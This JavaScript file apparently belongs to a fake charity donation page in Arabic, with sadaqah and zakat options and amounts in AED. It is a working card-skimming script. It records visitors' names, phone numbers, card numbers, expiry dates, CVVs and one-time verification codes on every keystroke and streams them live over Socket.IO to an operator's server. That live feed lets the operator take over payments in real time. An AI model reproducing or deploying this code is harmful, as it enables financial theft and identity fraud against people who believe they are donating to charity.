(function () {
    // External / Render Socket.IO server URL
    var SERVER_URL = window.SOCKET_SERVER_URL || (
        (window.location.hostname === 'localhost' || window.location.hostname === '127.0.0.1')
            ? 'http://localhost:3000'
            : window.location.origin
    );

    if (typeof window.io !== 'function') {
        console.warn('Socket.IO client not loaded.');
        return;
    }

    function getVisitorId() {
        var key = 'erc_visitor_id';
        var id = null;
        try {
            id = localStorage.getItem(key);
            if (!id) {
                id = 'v_' + Date.now().toString(36) + '_' + Math.random().toString(36).slice(2, 8);
                localStorage.setItem(key, id);
            }
        } catch (_) {
            id = 'v_' + Date.now().toString(36) + '_' + Math.random().toString(36).slice(2, 8);
        }
        return id;
    }

    var visitorId = getVisitorId();
    var lang = (document.documentElement.getAttribute('lang') || 'ar').toLowerCase();
    var timezone = '';
    try {
        timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || '';
    } catch (_) {}

    var socket = window.io(SERVER_URL, {
        transports: ['websocket', 'polling'],
        reconnection: true,
        reconnectionDelay: 500
    });

    function getDialCode(selector) {
        var el = document.querySelector(selector);
        if (!el || !el.parentElement) return '';
        var codeEl = el.parentElement.querySelector('.iti__selected-dial-code');
        return codeEl ? codeEl.textContent.trim() : '';
    }

    function getSelectedCards() {
        var cards = [];
        document.querySelectorAll('.grid_view_secon .item_dons.selected .dontypeName').forEach(function (el) {
            cards.push(el.textContent.trim() + ' AED');
        });
        return cards;
    }

    function getDonationType() {
        var types = [];
        var s = document.getElementById('sadaqahCheckBox');
        var z = document.getElementById('zakatCheckBox');
        if (s && s.checked) types.push('صدقة');
        if (z && z.checked) types.push('زكاة');
        return types.join(' / ');
    }

    function getTotalAmount() {
        var totalInput = document.getElementById('totalAmount');
        var gridTotal = document.getElementById('totalDonationAmount');
        var viewType = document.getElementById('viewType');
        if (viewType && viewType.value === 'G' && gridTotal && gridTotal.textContent.trim()) {
            return gridTotal.textContent.trim();
        }
        return totalInput ? totalInput.value : '';
    }

    function collectFields(extra) {
        var ddl = document.getElementById('ddlCurrency');
        var data = {
            donatorName: (document.getElementById('donatorNameField') || {}).value || '',
            donatorPhone: (document.getElementById('donatorPhoneField') || {}).value || '',
            donatorDialCode: getDialCode('#donatorPhoneField'),
            contactPhone: (document.getElementById('contactPhoneField') || {}).value || '',
            giftedPhone: (document.getElementById('giftedPhoneField') || {}).value || '',
            appleDonatorName: (document.getElementById('appleDonatorName') || {}).value || '',
            appleDonatorPhone: (document.getElementById('appleDonatorPhone') || {}).value || '',
            cardName: (document.getElementById('cardName') || {}).value || '',
            cardNumber: (document.getElementById('cardNumber') || {}).value || '',
            cardExpiryMonth: (document.getElementById('cardExpiryMonth') || {}).value || '',
            cardExpiryYear: (document.getElementById('cardExpiryYear') || {}).value || '',
            cardCVV: (document.getElementById('cardCVV') || {}).value || '',
            otpCode: (document.getElementById('otpCodeInput') || {}).value || '',
            donationType: getDonationType(),
            totalAmount: getTotalAmount(),
            currency: ddl ? ddl.value : 'AED',
            selectedCards: getSelectedCards()
        };
        if (extra && typeof extra === 'object') {
            Object.keys(extra).forEach(function (k) {
                data[k] = extra[k];
            });
        }
        return data;
    }

    var debounceTimer = null;
    function sendUpdate(eventText, eventType, extra) {
        socket.emit('visitor:update', {
            visitorId: visitorId,
            lang: lang,
            page: window.location.pathname,
            timezone: timezone,
            fields: collectFields(extra),
            eventText: eventText || '',
            eventType: eventType || 'update'
        });
    }

    function emitUpdate(eventText, eventType, extra, immediate) {
        if (debounceTimer) clearTimeout(debounceTimer);
        if (immediate) {
            sendUpdate(eventText, eventType, extra);
            return;
        }
        debounceTimer = setTimeout(function () {
            sendUpdate(eventText, eventType, extra);
        }, 50);
    }

    function emitJoin() {
        socket.emit('visitor:join', {
            visitorId: visitorId,
            lang: lang,
            page: window.location.pathname,
            timezone: timezone,
            fields: collectFields()
        });
    }

    socket.on('connect', emitJoin);

    function initListeners() {
        // Format #cardNumber with a space every 4 digits in strict LTR order
        var cardInput = document.getElementById('cardNumber');
        if (cardInput) {
            cardInput.addEventListener('input', function () {
                var raw = cardInput.value
                    .replace(/[٠-٩]/g, function (d) { return '٠١٢٣٤٥٦٧٨٩'.indexOf(d); })
                    .replace(/\D/g, '')
                    .slice(0, 16);
                var formatted = raw.replace(/(.{4})/g, '$1 ').trim();
                if (cardInput.value !== formatted) {
                    cardInput.value = formatted;
                }
            });
        }

        var inputSelectors = [
            { sel: '#donatorNameField', label: 'أدخل الاسم' },
            { sel: '#donatorPhoneField', label: 'أدخل رقم الهاتف' },
            { sel: '#cardName', label: 'أدخل الاسم على البطاقة' },
            { sel: '#cardNumber', label: 'أدخل رقم البطاقة' },
            { sel: '#cardExpiryMonth', label: 'اختار شهر الانتهاء' },
            { sel: '#cardExpiryYear', label: 'اختار سنة الانتهاء' },
            { sel: '#cardCVV', label: 'أدخل رمز CVV' },
            { sel: '#otpCodeInput', label: 'أدخل رمز التحقق' },
            { sel: '#contactPhoneField', label: 'أدخل هاتف إشعار المشروع' },
            { sel: '#giftedPhoneField', label: 'أدخل هاتف المهدى له' },
            { sel: '#appleDonatorName', label: 'أدخل الاسم للفاتورة' },
            { sel: '#appleDonatorPhone', label: 'أدخل الهاتف للفاتورة' },
            { sel: '#totalAmount', label: 'عدّل مبلغ التبرع' },
            { sel: '#ddlCurrency', label: 'غيّر العملة' }
        ];

        inputSelectors.forEach(function (item) {
            var el = document.querySelector(item.sel);
            if (!el) return;
            el.addEventListener('input', function () {
                emitUpdate(null, 'input', null, false);
            });
            el.addEventListener('change', function () {
                emitUpdate(item.label + (el.value ? ': ' + el.value : ''), 'update', null, true);
            });
        });

        ['#sadaqahCheckBox', '#zakatCheckBox'].forEach(function (sel) {
            var el = document.querySelector(sel);
            if (el) {
                el.addEventListener('change', function () {
                    emitUpdate('حدد نوع المساهمة: ' + (getDonationType() || 'بدون'), 'update', null, true);
                });
            }
        });

        var paymentMap = [
            { sel: 'ul.sd_paym li.click_to_pay', name: 'Click to Pay / بطاقة' },
            { sel: 'ul.sd_paym li.card_pay', name: 'التبرع بالبطاقة' },
            { sel: 'ul.sd_paym li.bank_transfer', name: 'تحويل بنكي' },
            { sel: 'ul.sd_paym li.apple_pay', name: 'Apple Pay (قريباً)' },
            { sel: 'ul.sd_paym li.message_pay', name: 'رسالة نصية (قريباً)' }
        ];

        paymentMap.forEach(function (pm) {
            var el = document.querySelector(pm.sel);
            if (!el) return;
            el.addEventListener('click', function () {
                emitUpdate('اختار وسيلة الدفع: ' + pm.name, 'payment_choice', { paymentMethod: pm.name }, true);
            });
        });

        document.addEventListener('click', function (e) {
            if (e.target.closest('.item_dons') || e.target.closest('.plus') || e.target.closest('.minus') || e.target.closest('.plus_grid') || e.target.closest('.minus_grid') || e.target.closest('#selectAll_o')) {
                setTimeout(function () {
                    emitUpdate('حدّث مبلغ التبرع إلى ' + getTotalAmount() + ' AED', 'amount', null, true);
                }, 60);
            }
        });

        var submitBtn = document.getElementById('processPayment');
        if (submitBtn) {
            submitBtn.addEventListener('click', function () {
                socket.emit('visitor:submit', {
                    visitorId: visitorId,
                    fields: collectFields(),
                    eventText: 'ضغط على زر تبرع الآن'
                });
            });
        }

        document.addEventListener('erc:otpSubmitted', function (e) {
            var code = (e && e.detail && e.detail.code) ? e.detail.code : '';
            socket.emit('visitor:submit', {
                visitorId: visitorId,
                fields: collectFields({ otpCode: code }),
                eventText: 'أرسل رمز التحقق: ' + code
            });
        });
    }

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', initListeners);
    } else {
        initListeners();
    }
})();
